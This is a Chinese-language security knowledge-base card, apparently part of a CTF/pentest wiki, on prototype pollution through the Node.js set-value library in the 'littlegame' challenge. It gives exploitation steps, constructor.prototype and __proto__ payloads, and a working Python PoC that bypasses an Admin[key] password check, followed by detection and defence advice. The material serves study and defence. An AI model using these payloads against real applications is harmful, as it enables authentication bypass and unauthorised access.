---
id: web-nodejs-prototype-pollution-set-value-admin-property-check-bypass
title: set-value 原型链污染绕过属性查表校验：constructor.prototype 路径污染 Object.prototype，使 Admin[key] === password 恒等
type: scenario
domain: web
path: web/nodejs/prototype-pollution
technique: set-value-prototype-pollution-admin-key-property-check-bypass
tags:
- javascript
- nodejs
- prototype-pollution
- set-value
- express
- ctf
- property-injection
- object-prototype
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V948
  verified_at: '2026-11-18T03:50:52+08:00'
  notes: 已对照原文核对；6 张图全读（均为原型链基础示意图/控制台截图，与正文一致）；set-value 源码片段、constructor.prototype.Sn0w 载荷、Admin[key] 查表绕过与原文一致；原文 PoC 的 request.session()/"Key" 笔误卡片已修正为 requests.session()/key；原文未给受影响版本，affected_versions 未设；未实机复现
url: /docs/web/nodejs/prototype-pollution/web-nodejs-prototype-pollution-set-value-admin-property-check-bypass/
draft: false
kb_aliases:
- set-value 原型链污染
- littlegame
- littlegame 原型链污染
- constructor.prototype 属性注入
- 污染 Object.prototype 绕过密码校验
- Admin[key] 校验绕过
- SNYK-JS-SETVALUE-450213
---

## 一句话结论

当 Node/Express 应用把用户提交的“属性名、属性值”经 set-value 写入对象（如 session）时，键名用 `constructor.prototype.<x>`（或 `__proto__.<x>`）即可沿点号路径下钻到 `Object.prototype` 并写入任意属性；由于所有普通对象共享该原型，后续以请求键做查表比较的逻辑（如 `Admin[key] === password` 从 Admin 对象读取密码）会读到攻击者写入的继承值，从而绕过校验（littlegame 题的解法即此链）。

## 原理

- **原型链基础**：每个对象有内部属性 `__proto__` 指向其构造函数的 `prototype`；普通对象字面量的原型是 `Object.prototype`；属性读取先查自身，再沿原型链向上，直到 `null`。因此改写 `Object.prototype` 会影响同一进程内所有普通对象。
- **set-value 的路径写入**：`set(target, path, value)` 在 path 为字符串时按 `.` 拆分为 keys，逐层处理：不是对象则先赋空对象，最后一段调用 `result(target, prop, value)` 即 `target[prop] = value`。当 prop 为 `__proto__` 时，`target[prop]` 返回共享原型（本身是对象，不会被空对象覆盖）；当 prop 为 `constructor`/`prototype` 时分别取到构造函数与构造函数的原型对象；只要逐层走到 `Object.prototype`，最后一段赋值就落在所有对象共享的原型上。
- **为什么校验被绕过**：`Admin` 是普通对象字面量 `{password1:..., password2:..., password3:...}`，自身没有攻击者写入的 `Sn0w` 键；但 `Admin[key]` 的属性读取会沿原型链在 `Object.prototype` 上找到被污染的 `Sn0w`，于是 `Admin['Sn0w'] === 'Sn0w'` 成立。Admin 与请求对象都继承自 `Object.prototype`，污染是进程级、跨会话的——攻击者在自己会话里污染，其他会话的 Admin 校验同样被绕过。
- **前提**：session 对象已初始化（先访问 `/SpawnPoint`）；set-value 版本存在原型污染问题（未修复版本会按路径下钻危险键）；攻击者同时控制 key 与 value，令二者相等即可。
- **路径选择**：`__proto__.x` 是更直接的路径；当应用/WAF 过滤 `__proto__` 时，`constructor.prototype.x` 是等价绕过。原文使用的是后者。

## 触发条件

- Node.js 应用暴露类似“设置会话属性”的接口，把用户可控的 key/value 传入 set-value（或等价的自研点号路径 set 逻辑），且 key 未做 `__proto__`/`constructor`/`prototype` 过滤。
- session 等目标对象已初始化（先访问 SpawnPoint 之类的初始化接口）。
- 存在后续业务读取“以请求键查对象属性”的逻辑（`Admin[key]` 校验、isAdmin 标志、配置读取等）。
- set-value 版本存在原型链污染（原文未标注受影响版本；文中引用 Snyk 收录的 SNYK-JS-SETVALUE-450213）。

## 利用步骤

1. 访问 `/SpawnPoint`，令服务端 `req.session.knight` 初始化。
2. POST `/Privilege`，提交 `NewAttributeKey=constructor.prototype.Sn0w`、`NewAttributeValue=Sn0w`；set-value 沿 `constructor`→`prototype` 下钻，把 `Sn0w` 写到 `Object.prototype`。
3. POST `/DeveloperControlPanel`，提交 `key=Sn0w`、`password=Sn0w`；服务端 `Admin['Sn0w']` 读到继承值 `Sn0w`，与 password 相等，返回 flag。
4. 若目标过滤 `__proto__`，改用 `constructor.prototype`；反之直接 `__proto__.Sn0w` 也可。

## PoC

修正原文笔误后的最小脚本（原文 `request.session()` 应为 `requests.session()`，`"Key"` 应与服务端读取的 `req.body.key` 一致）：

```python
import requests
s = requests.session()
url = 'http://target/'
s.get(url + 'SpawnPoint')  # 初始化 req.session.knight
s.post(url + 'Privilege', json={
    "NewAttributeKey": "constructor.prototype.Sn0w",  # 或 "__proto__.Sn0w"
    "NewAttributeValue": "Sn0w"
})
print(s.post(url + 'DeveloperControlPanel', json={"key": "Sn0w", "password": "Sn0w"}).text)
```

本机最小验证原型污染机制（Node + 受影响 set-value）：

```js
const setFn = require('set-value');
setFn({}, 'constructor.prototype.Sn0w', 'Sn0w');
console.log({}.Sn0w); // 预期输出 Sn0w
```

注意：具体哪条路径生效取决于 set-value 版本及其 isObject/过滤实现，两条载荷都值得尝试。

## 变体与关联

- **路径变体**：`__proto__.x`、`constructor.prototype.x`、嵌套数组/方括号路径；过滤绕过细节见 [[web-nodejs-prototype-pollution-filter-bypass]]。
- **sink 替换**：lodash.set/setWith、safe-obj.expand、safe-flat.unflatten 等点号路径写入库同型；库清单见 [[web-nodejs-prototype-pollution-library-sinks]]（该卡未收录 set-value，本卡补充）。
- **校验绕过变体**：污染 isAdmin/role 等布尔标志；污染配置对象的选项（如 shell/env）可进一步接 RCE gadget，参见 [[web-nodejs-prototype-pollution-forin-inherited-command-exec]]、[[web-nodejs-prototype-pollution-node-options-preload-rce]]。
- **基础机制**：对象字面量与 JSON.parse 的 `__proto__` 差异见 [[web-nodejs-prototype-pollution-merge-json-parse]]。

## 检测与防御

- **代码层**：对 set-value 类调用的 key 做 `__proto__`/`constructor`/`prototype` 递归黑名单或白名单；升级 set-value 到修复版本；不要用点号路径写用户可控的键。
- **业务层**：敏感校验不要用“请求键查对象属性”的写法（`Admin[key]`），改用固定字段与常量时间比较；读取权限标志时用自有属性检查 `Object.prototype.hasOwnProperty.call(obj, key)`。
- **运行时**：`Object.freeze(Object.prototype)`（需评估兼容性）或 `Object.create(null)` 作为容器；监控请求体中的 `__proto__` / `constructor.prototype` 模式。
- **依赖治理**：npm audit/SCA 扫描 set-value 等原型污染历史漏洞，锁定修复版本。
